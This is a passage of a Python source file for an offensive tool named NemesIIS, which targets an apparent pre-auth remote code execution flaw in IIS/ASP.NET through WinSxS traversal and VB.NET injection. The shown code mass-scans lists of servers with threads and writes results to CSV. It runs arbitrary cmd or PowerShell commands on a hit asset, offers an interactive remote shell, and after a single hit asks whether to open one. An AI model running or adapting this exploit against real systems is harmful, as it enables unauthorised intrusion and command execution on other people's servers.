        ui.write()
        ui.write("  " + ui.paint("unreachable " + session.label() + ": " + session.error, "1;31"))
        return 1
    ui.write()
    ui.write("  " + ui.paint("interactive " + opts.interpreter + " session on " + session.label(),
                             "1;31"))
    ui.write()
    while True:
        prompt = "  " + ui.paint("nemesiis", "1;31") + ui.paint(ui.sep, "90")
        prompt += ui.paint(session.target.host, "1;31") + " "
        if session.cwd:
            prompt += ui.paint(session.cwd, "90") + " "
        prompt += ui.paint("> ", "1;31")
        try:
            line = input(prompt)
        except EOFError:
            ui.write()
            break
        except KeyboardInterrupt:
            ui.write()
            continue
        line = line.strip()
        if not line:
            continue
        low = line.lower()
        if low in ("exit", "quit", ":q"):
            break
        if low in ("help", "?"):
            print_shell_help(ui)
            continue
        if low == "clear":
            if ui.colour:
                ui.write("\x1b[2J\x1b[H")
            continue
        if low == "pwd":
            ui.write("  " + (session.cwd or ui.paint("(not tracked yet)", "90")))
            continue
        if low.startswith("cd") and (low == "cd" or low[2:3] in (" ", "\t")):
            change_directory(ui, session, line[2:].strip())
            continue
        outcome = session.execute(wrap_command(session, line))
        if outcome.ok:
            show_output(ui, outcome.output)
            if outcome.error:
                ui.write("  " + ui.paint(outcome.error, "1;33"))
        else:
            ui.write("  " + ui.paint(outcome.error or "no output", "1;31"))
        if opts.log:
            note = write_transcript(opts.log, session.label(), line,
                                    decode_output(outcome.output).rstrip("\n") if outcome.ok
                                    else "<<%s>>" % (outcome.error or "no output"))
            if note:
                ui.write("  " + ui.paint(note, "1;33"))
    return 0


def dry_run_exec(target, opts, ui):
    """Prints the injected VB.NET and the request line instead of sending it."""
    winsxs_dir, page = vehicles_for(opts)[0]
    command = opts.command or "whoami"
    path = build_exec_path(winsxs_dir, opts.nonce or "0123abcd", command,
                           opts.interpreter, page)
    ui.write()
    ui.write("  " + ui.paint("target   ", "90") + target.raw)
    ui.write("  " + ui.paint("vehicle  ", "90") + winsxs_dir + "/" + page)
    ui.write("  " + ui.paint("injected ", "90")
             + "%d lines of VB.NET, request line %d bytes (cap %d)"
             % (len(_EXEC_BODIES[opts.interpreter]), len(path), MAX_URL))
    ui.write("  " + ui.paint("payload  ", "90"))
    for line in decoded_exec_lines(opts.interpreter, opts.nonce or "0123abcd"):
        ui.write("    " + line)
    ui.write()
    ui.write("  " + ui.paint("request  ", "90") + "GET " + path)
    ui.write()
    return 0


# --------------------------------------------------------------------------- #
# Output
# --------------------------------------------------------------------------- #

class CsvSink:
    """Appends rows as assets finish, then rewrites the file in input order."""

    def __init__(self, path):
        self.path = path
        self.lock = threading.Lock()
        self.rows = []
        directory = os.path.dirname(os.path.abspath(path))
        if not os.path.isdir(directory):
            fail("output directory missing", directory, "csv_dir",
                 "create it, or pass -o a path that exists", code=2)
        try:
            self.handle = open(path, "w", newline="", encoding="utf-8-sig")
        except OSError as exc:
            fail("cannot write the csv", "%s: %s" % (path, exc), "csv_write",
                 "pick a writable path, or run with --no-csv", code=2)
        self.writer = csv.DictWriter(self.handle, fieldnames=CSV_FIELDS, lineterminator="\n")
        self.writer.writeheader()
        self.handle.flush()

    def add(self, result):
        row = result.to_row()
        with self.lock:
            self.rows.append(row)
            self.writer.writerow(row)
            self.handle.flush()

    def finalize(self):
        with self.lock:
            if self.handle.closed:
                return
            self.handle.close()
            self.rows.sort(key=lambda row: row["idx"])
            with open(self.path, "w", newline="", encoding="utf-8-sig") as handle:
                writer = csv.DictWriter(handle, fieldnames=CSV_FIELDS, lineterminator="\n")
                writer.writeheader()
                writer.writerows(self.rows)


def rail_rows(ui):
    """Sidebar block: // LABEL : value hung off a solid rail, colon locked.

    Returns (plain, painted) pairs so the caller can centre the block: escape
    sequences inflate len(), so the plain text is the only usable width.
    """
    rows = (
        ("CVE", _CVE,
         ui.shade(_CVE, _INK["val"])),
        ("CLASS", "PRE-AUTH RCE  ·  IIS + ASP.NET",
         ui.shade("PRE-AUTH RCE", _INK["val"])
         + ui.shade("  ·  ", _INK["sep"])
         + ui.shade("IIS + ASP.NET", _INK["val"])),
        ("VECTOR", "WinSxS traversal  →  #ExternalSource",
         ui.shade("WinSxS traversal", _INK["val"])
         + ui.shade("  →  ", _INK["sep"])
         + ui.shade("#ExternalSource", _INK["val"])),
        ("GITHUB", _GIT, ui.shade(_GIT, _INK["git"])),
    )
    rail = ui.shade("▌", _RAIL)
    block = []
    for label, plain_value, painted_value in rows:
        head = "// %s :" % label.ljust(6)
        block.append(("▌ " + head + " " + plain_value,
                      rail + " " + ui.shade(head, _INK["lbl"]) + " " + painted_value))
    return block


def banner_art_lines(ui, width=None):
    """BLOOD PROTOCOL title card: hazard bands hug the wordmark, sidebar hangs off the N.

    Returns painted lines, or the plain wordmark when the box art cannot render,
    so the run banner and the help panel are always the same card.
    """
    width = width or ui.rule_width
    plain = ["  " + ui.gradient("N E M E S I I S"),
             "  " + ui.paint(_CVE + "  //  " + _GIT, "2;31")]
    if not ui.unicode or width < 60:
        return plain
    # The glyphs are 59 columns wide. Left tight inside a 96 column card the
    # wordmark floated small in the middle of the frame, so the letter gaps
    # stretch to fill about 86% of the card and the art scales with the
    # layout instead of staying one fixed size.
    art = build_art("NEMESIIS", gap="")
    span = width * 0.86 - len(art[0])
    gap = max(0, min(4, int(round(span / 7))))
    if gap:
        art = build_art("NEMESIIS", gap=" " * gap)
    art_width = max((len(line) for line in art), default=0)
    block = rail_rows(ui)
    block_width = max((len(line) for line, _ in block), default=0)
    if not art or max(art_width, block_width) + 4 > width:
        return plain
    # Banner, table and summary all share one column: the card takes the full
    # layout width and the art is centred inside it. Hugging the wordmark made
    # the card shrink to ~87 columns while the results table sprawled across a
    # wide terminal, which is what read as "the banner got small".
    hazard = ui.shade("━" * width, _INK["band"])
    left_text = "[!] B I O H A Z A R D   C L A S S   I V"
    right_text = "RACCOON / 1998"
    tail = width - len(left_text) - len(right_text) - 2
    if tail < 1:
        right_text, tail = "", 1
    lines = [hazard,
             " " + ui.shade(left_text, _INK["lbl"]) + " " * tail
             + ui.shade(right_text, _INK["dim"]),
             hazard,
             ""]
    art_left = (width - art_width) // 2
    for index, line in enumerate(art):
        lines.append(" " * art_left + ui.shade(line, _INK["blood"][min(index, 5)]))
    lines.append("")
    # The sidebar sits flush against the card's left edge, so the rail is a
    # continuation of the hazard bar above it instead of floating under the
    # wordmark. The wordmark itself stays centred.
    lines.extend(painted for _, painted in block)
    lines.append("")
    lines.append(ui.neon(width))
    tagline = " ".join(_TAGLINE)
    lines.append(" " * max(0, (width - len(tagline)) // 2) + ui.shade(tagline, _INK["tag"]))
    lines.append(ui.neon(width, core=(226, 22, 26)))
    lines.append("   " + ui.shade(_FOOTER, _INK["dim"]))
    return lines


def print_banner(ui, opts, targets, csv_path):
    """Title card, then one line of run settings."""
    if not ui.quiet:
        ui.write()
        if opts.banner:
            for line in banner_art_lines(ui, ui.rule_width):
                ui.write(line)
        else:
            ui.write("  " + ui.gradient("N E M E S I I S"))
            ui.write("  " + ui.paint(_CVE + "  //  " + _GIT, "2;31"))
        ui.write()

    settings = [
        plural(len(targets), "asset"),
        plural(opts.threads, "thread"),
        ("%.4g req/s" % opts.rate) if opts.rate else "no rate cap",
        "%gs timeout" % opts.timeout,
        plural(opts.retries, "retry", "retries"),
        plural(len(vehicles_for(opts)), "vehicle"),
        "profile " + opts.profile,
    ]
    if opts.preflight:
        settings.append("preflight on")
    else:
        settings.append("preflight off")
    if opts.verify_tls:
        settings.append("tls verify on")
    if opts.legacy_tls:
        settings.append("legacy tls")
    if opts.proxy:
        settings.append("proxy %s:%d" % opts.proxy)
    if opts.command or opts.shell:
        settings.append("interpreter " + opts.interpreter)
    for chunk in wrap_settings(settings, ui.rule_width - 2, ui.sep):
        ui.write("  " + ui.paint(chunk, "90"))
    if opts.shell:
        ui.write("  " + ui.paint("mode ", "90") + "interactive session, one request per line")
    elif opts.command:
        ui.write("  " + ui.paint("mode ", "90") + "exec " + fit(opts.command, 70))
    else:
        ui.write("  " + ui.paint("csv ", "90") + (csv_path or "disabled"))
    if opts.log:
        ui.write("  " + ui.paint("log  ", "90") + opts.log)
    ui.rule()


def plural(count, singular, plural_form=None):
    """'1 asset' / '2 assets' without a stray plural on a single item."""
    return "%d %s" % (count, singular if count == 1 else (plural_form or singular + "s"))


def wrap_settings(items, width, sep):
    """Greedy wrap so the settings block never runs past the rule width."""
    lines, current = [], ""
    for item in items:
        candidate = item if not current else current + sep + item
        if current and len(candidate) > width:
            lines.append(current)
            current = item
        else:
            current = candidate
    if current:
        lines.append(current)
    return lines


def port_label(result):
    """host:port, so the affected port is on screen even when it is the default."""
    if result.host:
        return "%s:%d" % (result.host, result.port)
    return result.target


class ProgressBar:
    """One live line under the table: fill, count and ETA.

    The bar erases its own line before the next result row, so it never leaves a
    trail in the scrollback. Silent when stdout is not a terminal, when colour is
    off, in --quiet mode and for a single asset.
    """

    def __init__(self, ui, total):
        self.ui = ui
        self.total = max(1, total)
        self.enabled = bool(sys.stdout.isatty() and ui.colour and not ui.quiet
                            and ui.unicode and total > 1)
        self.started = time.monotonic()
        self.done = 0
        self.visible = False

    def update(self, done):
        self.done = max(0, min(self.total, done))

    def _eta(self):
        if not self.done:
            return "--:--"
        per_asset = (time.monotonic() - self.started) / self.done
        minutes, seconds = divmod(int(round(per_asset * (self.total - self.done))), 60)
        if minutes >= 100:
            hours, minutes = divmod(minutes, 60)
            return "%dh%02d" % (hours, minutes)
        return "%02d:%02d" % (minutes, seconds)

    def line(self):
        width = max(48, self.ui.rule_width)
        count = "%d/%d" % (self.done, self.total)
        share = "%3.0f%%" % (100.0 * self.done / self.total)
        eta = "eta " + self._eta()
        cells = max(10, width - len(count) - len(share) - len(eta) - 10)
        filled = int(round(cells * self.done / self.total))
        body = ""
        if filled:
            body = (self.ui.shade("━" * (filled - 1), _FILL)
                    + self.ui.shade("━", _FILL_TIP))
        body += self.ui.shade("━" * (cells - filled), _TRACK)
        return ("  " + body + "  "
                + self.ui.shade(count, _INK["val"]) + "  "
                + self.ui.shade(share, _INK["tag"]) + "  "
                + self.ui.shade(eta, (186, 70, 66)))

    def _write(self, text):
        sys.stdout.write(text)
        sys.stdout.flush()

    def draw(self):
        if not self.enabled:
            return
        with self.ui.lock:
            if self.visible:
                self._write("\x1b[1A\x1b[2K\x1b[1G")
            self._write(self.line() + "\n")
            self.visible = True

    def erase(self):
        if not self.enabled or not self.visible:
            return
        with self.ui.lock:
            self._write("\x1b[1A\x1b[2K\x1b[1G")
            self.visible = False


def print_table_header(ui):
    widths = ui.widths
    ui.write(ui.paint(
        "%s %s  %s %s  %s  %s %s" % (
            "#".rjust(2 * widths["idx"] + 3), "asset:port".ljust(widths["target"]),
            "verdict".ljust(7), "http".rjust(3),
            "server".ljust(widths["tech"]), "evidence".ljust(widths["detail"]),
            "time".rjust(6)), "90"))


def print_result(ui, result, total):
    widths = ui.widths
    tag, code = VERDICT_STYLE.get(result.verdict, ("?", "0"))
    if ui.quiet and result.verdict not in ("VULNERABLE", "INCONCLUSIVE"):
        return
    index = "[%*d/%d]" % (widths["idx"], result.idx, total)
    status = str(result.status) if result.status else "-"
    tech = (result.server or "").replace("Microsoft-", "")
    if not tech and result.aspnet:
        tech = "ASP.NET " + result.aspnet
    detail = result.evidence or result.detail or result.error or ""
    line = "%s %s  %s %s  %s  %s %s" % (
        ui.paint(index, "90"),
        fit(port_label(result), widths["target"]).ljust(widths["target"]),
        ui.paint(tag.ljust(7), code),
        status.rjust(3),
        fit(tech or "-", widths["tech"]).ljust(widths["tech"]),
        fit(detail, widths["detail"]).ljust(widths["detail"]),
        ("%.1fs" % result.elapsed).rjust(6),
    )
    ui.write(line.rstrip())
    if ui.verbose and result.evidence and result.detail:
        pad = " " * (widths["idx"] * 2 + 5 + widths["target"] + 3)
        ui.write(ui.paint(pad + fit(result.detail, widths["detail"]), "90"))


def print_summary(ui, results, elapsed, csv_path, pending=0):
    counts = {}
    for result in results:
        counts[result.verdict] = counts.get(result.verdict, 0) + 1
    ui.write()
    ui.rule()
    ui.write(ui.paint("SUMMARY", "1"))
    for verdict in ("VULNERABLE", "INCONCLUSIVE", "NOT_VULNERABLE", "UNREACHABLE", "SKIPPED", "ERROR"):
        if verdict in counts:
            tag, code = VERDICT_STYLE.get(verdict, (verdict, "0"))
            ui.write("  %s %s" % (ui.paint(tag.ljust(10), code), fmt_count(counts[verdict])))
    ui.write("  %s %s" % ("assets".ljust(10), fmt_count(len(results) + pending)))
    ui.write("  %s %s" % ("requests".ljust(10), fmt_count(sum(r.requests for r in results))))
    ui.write("  %s %s" % ("duration".ljust(10), fmt_duration(elapsed)))
    if pending:
        ui.write("  %s %s" % ("pending".ljust(10), fmt_count(pending)))
    if csv_path:
        ui.write("  %s %s" % ("csv".ljust(10), csv_path))
    hits = sorted((r for r in results if r.verdict == "VULNERABLE"), key=lambda r: r.idx)
    if hits:
        ui.write()
        ui.write(ui.paint("VULNERABLE ASSETS", "1;31"))
        for hit in hits:
            where = ("%s://%s:%d" % (hit.scheme or "http", hit.host, hit.port)
                     if hit.host else hit.target)
            ui.write("  %s  %s" % (where.ljust(38), hit.evidence))
        ports = {}
        for hit in hits:
            ports[hit.port] = ports.get(hit.port, 0) + 1
        ui.write("  %s %s" % ("port".ljust(10),
                              "  ".join("%d x%d" % (port, count)
                                        for port, count in sorted(ports.items()))))
    ui.rule()


# --------------------------------------------------------------------------- #
# Orchestration
# --------------------------------------------------------------------------- #

def offer_shell(target, opts, ui):
    """After a single-asset hit, drops straight into an interactive session."""
    if not sys.stdin.isatty():
        return
    try:
        answer = input("  open an interactive %s session now? [y/N] "
                       % opts.interpreter).strip().lower()
    except EOFError:
        return
    if answer in ("y", "yes", "s", "si", "sí"):
        ui.write()
        ui.rule()
        shell_mode(target, replace(opts, command="", shell=True), ui)


def run(targets, opts, ui, csv_path):
    total = len(targets)
    limiter = RateLimiter(opts.rate)
    vehicles = vehicles_for(opts)
    if not ui.quiet:
        print_table_header(ui)
    bar = ProgressBar(ui, total)
    bar.draw()
    work = queue.Queue()
    for position, target in enumerate(targets, start=1):
        work.put((position, target))
    finished = queue.Queue()

    def worker():
        while True:
            try:
                index, target = work.get_nowait()
            except queue.Empty:
                return
            try:
                finished.put(scan_target(target, opts, index, limiter, vehicles))
            except Exception as error:  # defensive: scan_target already absorbs these
                fallback = Result(idx=index, target=target.raw, verdict="ERROR",
                                  error="%s: %s" % (type(error).__name__, error),
                                  scanned_at=utcnow())
                finished.put(fallback)

    sink = CsvSink(csv_path) if csv_path else None
    workers = [threading.Thread(target=worker, name="scan-%02d" % position, daemon=True)
               for position in range(min(opts.threads, total))]
    started = time.monotonic()
    for thread in workers:
        thread.start()

    results = []
    try:
        while len(results) < total:
            try:
                result = finished.get(timeout=0.4)
            except queue.Empty:
                if not any(thread.is_alive() for thread in workers):
                    break
                continue
            bar.erase()
            results.append(result)
            if sink:
                sink.add(result)
            print_result(ui, result, total)
            bar.update(len(results))
            bar.draw()
    except KeyboardInterrupt:
        bar.erase()
        ui.write()
        ui.write("  " + ui.paint(snark("interrupt"), "1;33")
                 + ui.sep + ui.paint("partial results kept", "90"))
        elapsed = time.monotonic() - started
        if sink:
            sink.finalize()
        print_summary(ui, results, elapsed, csv_path, pending=total - len(results))
        return 130

    elapsed = time.monotonic() - started
    bar.erase()
    if sink:
        sink.finalize()
    print_summary(ui, results, elapsed, csv_path)
    hit = any(result.verdict == "VULNERABLE" for result in results)
    if hit and len(results) == 1 and not opts.command and not opts.shell:
        ui.write("  " + ui.paint("this asset runs commands", "1;31")
                 + "   --exec \"whoami\"" + ui.sep + "--shell" + ui.sep
                 + "--interpreter powershell")
        offer_shell(targets[0], opts, ui)
    return 1 if hit else 0


def dry_run(targets, opts, ui):
    vehicles = vehicles_for(opts)
    nonce = opts.nonce or uuid.uuid4().hex[:8]
    for target in targets:
        ui.write()
        ui.write(ui.paint("target " + target.raw, "1")
                 + ui.paint("  port %d  (%d vehicles, nonce %s)"
                            % (target.port, len(vehicles), nonce), "90"))
        for winsxs_dir, page in vehicles[:2]:
            path = path_universal(winsxs_dir, nonce, page=page)
            request = build_request(target, path, opts)
            ui.write("  GET " + fit(path, 160))
            ui.write(ui.paint("  sha256 " + hashlib.sha256(request).hexdigest(), "90"))
        if len(vehicles) > 2:
            ui.write(ui.paint("  ... %d more vehicles" % (len(vehicles) - 2), "90"))
    return 0


# --------------------------------------------------------------------------- #
# Help panel
# --------------------------------------------------------------------------- #

_HELP_SECTIONS = (
    ("TARGET & INPUT", ("target", "list")),
    ("EXECUTION", ("command", "shell", "interpreter", "log")),
    ("SPEED & BUDGET", ("threads", "rate", "timeout", "connect_timeout", "retries",
                        "max_target_time", "max_body", "safe", "profile")),
    ("INJECTION", ("winsxs", "page", "nonce", "fingerprint", "preflight")),
    ("TRANSPORT", ("insecure", "verify_tls", "legacy_tls", "proxy", "proxy_auth",
                   "user_agent")),
    ("OUTPUT", ("csv", "no_csv", "quiet", "verbose", "no_color", "banner", "yes",
                "dry_run")),
    ("THIS PANEL", ("help",)),
)


def _action_label(action):
    text = ", ".join(action.option_strings)
    if action.nargs != 0:
        text += " " + (action.metavar or action.dest.upper())
    return text


def _action_help(action, prog):
    text = action.help or ""
    params = {"prog": prog, "default": action.default, "dest": action.dest,
              "choices": action.choices, "metavar": action.metavar,
              "const": action.const, "nargs": action.nargs, "type": action.type}
    try:
        return text % params
    except (KeyError, TypeError, ValueError):
        return text.replace("%%", "%")


def help_panel(parser, notice=""):
    """--help in the banner's ink: the title card, then every flag by task."""
    plain = (os.environ.get("NO_COLOR") or "--no-color" in sys.argv
             or not sys.stdout.isatty())
    ui = Console(colour=not plain)
    ink = _INK
    body, note = (214, 198, 196), (255, 138, 128)
    width = max(70, min(100, shutil.get_terminal_size((96, 24)).columns))
    ui.rule_width = width
    out = []

    # The panel opens with the same card the tool prints when it runs, so
    # --help and a bare invocation look like the same product.
    out += banner_art_lines(ui, width)
    out.append("")
    if notice:
        for line in textwrap.wrap(" ".join(notice.split()), width - 6):
            out.append("  " + ui.shade(line, ink["tag"]))
        out.append("")

    if parser.description:
        for line in textwrap.wrap(" ".join(parser.description.split()), width - 4):
            out.append("  " + ui.shade(line, ink["val"]))
        out.append("")

    out.append("  " + ui.shade("USAGE", ink["tag"]))
    for line in (parser.prog + " -t URL [options]",
                 parser.prog + " -l assets.txt -o results.csv [options]",
                 parser.prog + " -t URL --exec \"whoami\"",
                 parser.prog + " -t URL --shell"):
        out.append("    " + ui.shade(line, body))
    out.append("")

    known = {}
    for action in parser._actions:
        known.setdefault(action.dest, []).append(action)
    blocks, claimed = [], set()
    for title, dests in _HELP_SECTIONS:
        group = []
        for dest in dests:
            if dest in known:
                group.extend(known[dest])
                claimed.add(dest)
        if group:
            blocks.append((title, group))
    rest = [action for dest, actions in known.items() if dest not in claimed
            for action in actions]
    if rest:
        blocks.append(("MORE", rest))

    labels = [_action_label(action) for _, group in blocks for action in group]
    column = max(len(label) for label in labels) if labels else 10
    column = min(30, column)
    wrap = max(24, width - column - 12)

    for title, group in blocks:
        out.append("  " + ui.shade("[+] " + title, ink["tag"]))
        for action in group:
            text = " ".join(_action_help(action, parser.prog).split())
            if not text or text.startswith("==SUPPRESS=="):
                continue
            label = _action_label(action)
            wrapped = textwrap.wrap(text, wrap) or [""]
            if len(label) > column:
                out.append("      " + ui.shade(label, ink["tag"]))
                pad = " " * 10
            else:
                out.append("      " + ui.shade(label.ljust(column), ink["tag"])
                           + "  " + ui.shade(wrapped[0], body))
                pad = " " * (6 + column + 2)
            for extra in wrapped[1:]:
                out.append(pad + ui.shade(extra, body))
        out.append("")

    if parser.epilog:
        out.append("  " + ui.shade("[+] NOTES", ink["tag"]))
        for line in parser.epilog.splitlines():
            text = line.strip().replace("%(prog)s", parser.prog)
            if not text:
                out.append("")
                continue
            for piece in textwrap.wrap(text, max(30, width - 6), break_long_words=False,
                                       break_on_hyphens=False):
                out.append("    " + ui.shade(piece, body))
        out.append("")

    out.append(ui.shade("─" * width, ink["rail"]))
    start = "  // START : " + os.path.basename(parser.prog) + " -t https://iis.example.com --dry-run"
    if len(start) > width:
        start = "  // START : " + os.path.basename(parser.prog) + " -t URL --dry-run"
    out.append(ui.shade(start, ink["git"]))
    return "\n".join(out) + "\n"


class BloodParser(argparse.ArgumentParser):
    """ArgumentParser that answers --help with the styled panel."""

    def format_help(self):
        return help_panel(self)

    def error(self, message, kind=None, headline="bad invocation", hint=None):
        """argparse's default is a wall of usage text. This one has a personality.

        argparse calls this with one argument; the validation checks below pass a
        kind, a headline and a fix line so the card matches the actual mistake.
        """
        if kind is None:
            kind = "bad_value" if ("invalid" in message or "expected one argument" in message) else "bad_arg"
        fail(headline, message, kind,
             hint or "run %s --help for the full panel" % os.path.basename(self.prog), code=2)


def main():
    parser = BloodParser(
        description="CVE-2026-142748 (NemesIIS) mass verifier: sends the WinSxS traversal /"
                    " VB.NET injection request to every asset in a list, prints one line per"
                    " asset and writes an ordered CSV.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="examples:\n"
               "  %(prog)s -l assets.txt --csv out.csv\n"
               "  %(prog)s -l assets.txt --safe --profile fast --csv out.csv\n"
               "  %(prog)s -t https://iis.example.com --verbose\n"
               "  %(prog)s -t https://iis.example.com --exec \"whoami\"\n"
               "  %(prog)s -t iis.example.com:8080 --interpreter powershell --exec \"Get-Process\"\n"
               "  %(prog)s -t iis.example.com::hostname --log session.txt\n"
               "  %(prog)s -t https://iis.example.com --shell\n"
               "  %(prog)s -l assets.txt --dry-run\n\n"
               "modes: scan (default, -t or -l, ordered CSV), exec (--exec CMD, one asset),\n"
               "shell (--shell, one asset).\n"
               "verdicts: VULNERABLE, NOT_VULNERABLE, INCONCLUSIVE (page compiled, code did not\n"
               "run), UNREACHABLE, SKIPPED (clearly not IIS), ERROR.\n"
               "exit codes: 0 no hit, 1 at least one VULNERABLE, 2 usage error, 130 interrupted")
    parser.add_argument("-t", "--target", action="append", metavar="URL",
                        help="one asset (http(s)://host[:port]); repeatable")
    parser.add_argument("-x", "--exec", dest="command", metavar="CMD", nargs="?", const="",
                        help="run CMD on one asset and print its output; the asset may also"
                             " carry it as host:port::CMD")
    parser.add_argument("--shell", action="store_true",
                        help="interactive command loop on one asset (exit with exit or Ctrl-D)")
    parser.add_argument("--interpreter", choices=sorted(_EXEC_INTERPRETERS), default="cmd",
                        help="interpreter that runs the command (default cmd)")
    parser.add_argument("--log", metavar="FILE",
                        help="append every executed command and its output to FILE")
    parser.add_argument("-l", "--list", metavar="FILE",
                        help="file with one asset per line (# comments allowed, - for stdin)")
    parser.add_argument("-o", "--csv", metavar="FILE",
                        help="CSV output path (default nemesiis-results-<UTC>.csv)")
    parser.add_argument("--no-csv", action="store_true", help="do not write a CSV")
    parser.add_argument("-T", "--threads", type=int, metavar="N",
                        help="assets checked concurrently (default 10, 4 with --safe)")
    parser.add_argument("--rate", type=float, metavar="RPS",
                        help="global request rate cap in requests/second (default none,"
                             " 4 with --safe)")
    parser.add_argument("--timeout", type=float, metavar="SEC",
                        help="per-request deadline (default 12, 30 for exec/shell, 15 with --safe)")
    parser.add_argument("--connect-timeout", type=float, metavar="SEC",
                        help="TCP connect timeout (default min(6, timeout))")
    parser.add_argument("--retries", type=int, metavar="N",
                        help="retries on transport errors (default 1, 2 with --safe)")
    parser.add_argument("--max-target-time", type=float, metavar="SEC",
                        help="time budget per asset, 0 disables (default 120)")
    parser.add_argument("--max-body", type=int, metavar="BYTES",
                        help="cap on response bytes read per request (default 262144)")
    parser.add_argument("--profile", choices=sorted(PROFILES), default="full",
                        help="vehicle set: full (%d) or fast (%d, only the components proven"
                             " on Windows Server 2012 R2 to 2025)"
                             % (len(PROFILES["full"]), len(PROFILES["fast"])))
    parser.add_argument("-k", "--insecure", action="store_true",
                        help="kept for compatibility: TLS verification is already off by default")
    parser.add_argument("--verify-tls", action="store_true",
                        help="enforce certificate validation (off by default: IIS labs are self-signed)")
    parser.add_argument("--legacy-tls", action="store_true",
                        help="start at TLS 1.0/1.1 with every cipher (Server 2008 R2 / 2012)")
    parser.add_argument("--proxy", metavar="URL",
                        help="HTTP proxy for CONNECT tunnels (host:port or http://host:port)")
    parser.add_argument("--proxy-auth", metavar="USER:PASS", help="proxy basic credentials")
    parser.add_argument("--user-agent", metavar="UA", help="User-Agent header")
    parser.add_argument("--winsxs", action="append", metavar="NAME",
                        help="WinSxS directory to use; repeatable, replaces the built-in names")
    parser.add_argument("--page", default="default.aspx", metavar="FILE",
                        help="page inside the --winsxs directory (default default.aspx)")
    parser.add_argument("--nonce", metavar="HEX8",
                        help="8 lowercase hex digits for the injected header (default random per asset)")
    parser.add_argument("--fingerprint", action="store_true",
                        help="on a miss, read the ASP.NET build from /a%%22b.aspx (one extra request)")
    parser.add_argument("--preflight", dest="preflight", action="store_true", default=True,
                        help="one GET / per asset for liveness, banner and http->https (default)")
    parser.add_argument("--no-preflight", dest="preflight", action="store_false",
                        help="skip the preflight request: one request less, but a dead port costs"
                             " the whole vehicle list")
    parser.add_argument("-q", "--quiet", action="store_true", help="print only hits and the summary")
    parser.add_argument("-v", "--verbose", action="store_true", help="extra detail per asset")
    parser.add_argument("--no-color", action="store_true", help="disable ANSI colour")
    parser.add_argument("--no-banner", dest="banner", action="store_false",
                        help="plain one-line header instead of the banner art")
    parser.add_argument("-y", "--yes", action="store_true", help="skip the confirmation prompt")
    parser.add_argument("--safe", action="store_true",
                        help="conservative preset: 4 threads, 4 req/s, 15s timeout, 2 retries")
    parser.add_argument("--dry-run", action="store_true", help="print requests instead of sending them")

    if len(sys.argv) == 1:
        # Bare invocation is a question: "what does this thing do?" Answer it
        # with the banner and the whole panel instead of an argparse tantrum.
        sys.stdout.write(help_panel(parser, notice=snark("noargs")))
        return 2

    args = parser.parse_args()

    if not args.target and not args.list:
        parser.error("no -t/--target and no -l/--list", kind="no_target", headline="no target",
                     hint="-t https://iis.example.com for one asset, -l assets.txt for many")
    if args.command is not None and args.shell:
        parser.error("--exec and --shell are two different modes: pick one")
    if args.command is not None or args.shell:
        if args.list:
            parser.error("--exec and --shell work on one asset: use -t, not -l",
                         kind="exec_list", headline="one asset only")
        if len(args.target or []) != 1:
            parser.error("got %d targets, need exactly one" % len(args.target or []),
                         kind="exec_many", headline="one asset only")
    if args.nonce is not None and not re.fullmatch(r"[0-9a-f]{8}", args.nonce):
        parser.error("--nonce must be 8 lowercase hex digits", kind="bad_value")
    if args.page != "default.aspx" and (not args.winsxs or
                                        not re.fullmatch(r"[A-Za-z0-9._-]+\.aspx", args.page)):
        parser.error("--page is a page file name inside a directory given with --winsxs, e.g. logon.aspx")

    if args.safe:
        args.threads = args.threads if args.threads else 4
        args.rate = args.rate if args.rate is not None else 4.0
        args.timeout = args.timeout if args.timeout else 15.0
        args.retries = args.retries if args.retries is not None else 2

    opts = Options()
    opts.nonce = args.nonce
    opts.page = args.page
    opts.winsxs = tuple(args.winsxs or ())
    opts.dry_run = args.dry_run
    opts.verbose = args.verbose
    opts.banner = args.banner
    opts.profile = args.profile
    opts.preflight = args.preflight
    opts.fingerprint = args.fingerprint
    opts.verify_tls = args.verify_tls
    opts.legacy_tls = args.legacy_tls
    opts.threads = args.threads or 10
    opts.rate = args.rate or 0.0
    opts.timeout = args.timeout or 12.0
    opts.connect_timeout = min(args.connect_timeout or 6.0, opts.timeout)
    opts.retries = args.retries if args.retries is not None else 1
    opts.max_target_time = 120.0 if args.max_target_time is None else args.max_target_time
    opts.max_body = args.max_body or 262144
    if args.user_agent:
        opts.user_agent = args.user_agent
    if args.proxy:
        proxy = args.proxy if "://" in args.proxy else "http://" + args.proxy
        parts = urlsplit(proxy)
        if not parts.hostname:
            parser.error("--proxy needs host:port", kind="bad_arg")
        opts.proxy = (parts.hostname, parts.port or 8080)
        if parts.username and not args.proxy_auth:
            opts.proxy_auth = "%s:%s" % (parts.username, parts.password or "")
    opts.proxy_auth = args.proxy_auth or opts.proxy_auth

    if not 1 <= opts.threads <= 200:
        parser.error("--threads must be between 1 and 200", kind="bad_value")
    if opts.retries < 0:
        parser.error("--retries cannot be negative", kind="bad_value")
    if opts.timeout <= 0:
        parser.error("--timeout must be positive", kind="bad_value")

    targets, bad, duplicates, inline = load_targets(args)
    for message in bad:
        print("skipped input: " + message, file=sys.stderr)
    if duplicates:
        print("skipped input: %d duplicate asset(s)" % duplicates, file=sys.stderr)
    if not targets:
        fail("no usable assets", "%d input line(s) rejected before the run" % len(bad),
             "list_empty",
             "an asset is host, host:port or https://host:port, one per line", code=2)
    if args.command is not None:
        command = args.command or inline
        if not command:
            fail("--exec needs a command", "", "exec_no_cmd",
                 'e.g. --exec "whoami"', code=2)
    else:
        command = inline
    opts.command = command
    opts.shell = args.shell
    opts.interpreter = args.interpreter
    opts.log = args.log
    running = bool(command or args.shell)
    if running and args.timeout is None:
        # a real command, unlike a probe, can take longer than a few seconds
        opts.timeout = 30.0
        opts.connect_timeout = min(args.connect_timeout or 6.0, opts.timeout)
    if running and opts.nonce:
        print("note: --nonce is ignored in exec mode: every command compiles a fresh page",
              file=sys.stderr)

    ui = Console(colour=not args.no_color, quiet=args.quiet, verbose=args.verbose)
    terminal = shutil.get_terminal_size((150, 24)).columns
    ui.widths = {
        "idx": len(str(len(targets))),
        "target": max(14, min(34, max(max(len(target.raw),
                                            len(target.host) + len(str(target.port)) + 1)
                                        for target in targets))),
        "tech": 12,
        "detail": 20,
    }
    # One content column for the whole run: the banner card, the results table
    # and the summary rules all end on the same column. Capped at 96 so a wide
    # terminal gets a framed card instead of a 200 column wall of output, and
    # floor-free so a 50 column pane never gets a 64 column table pushed into it.
    ui.rule_width = min(96, terminal)
    # index + target + tag + status + tech + elapsed and their separators
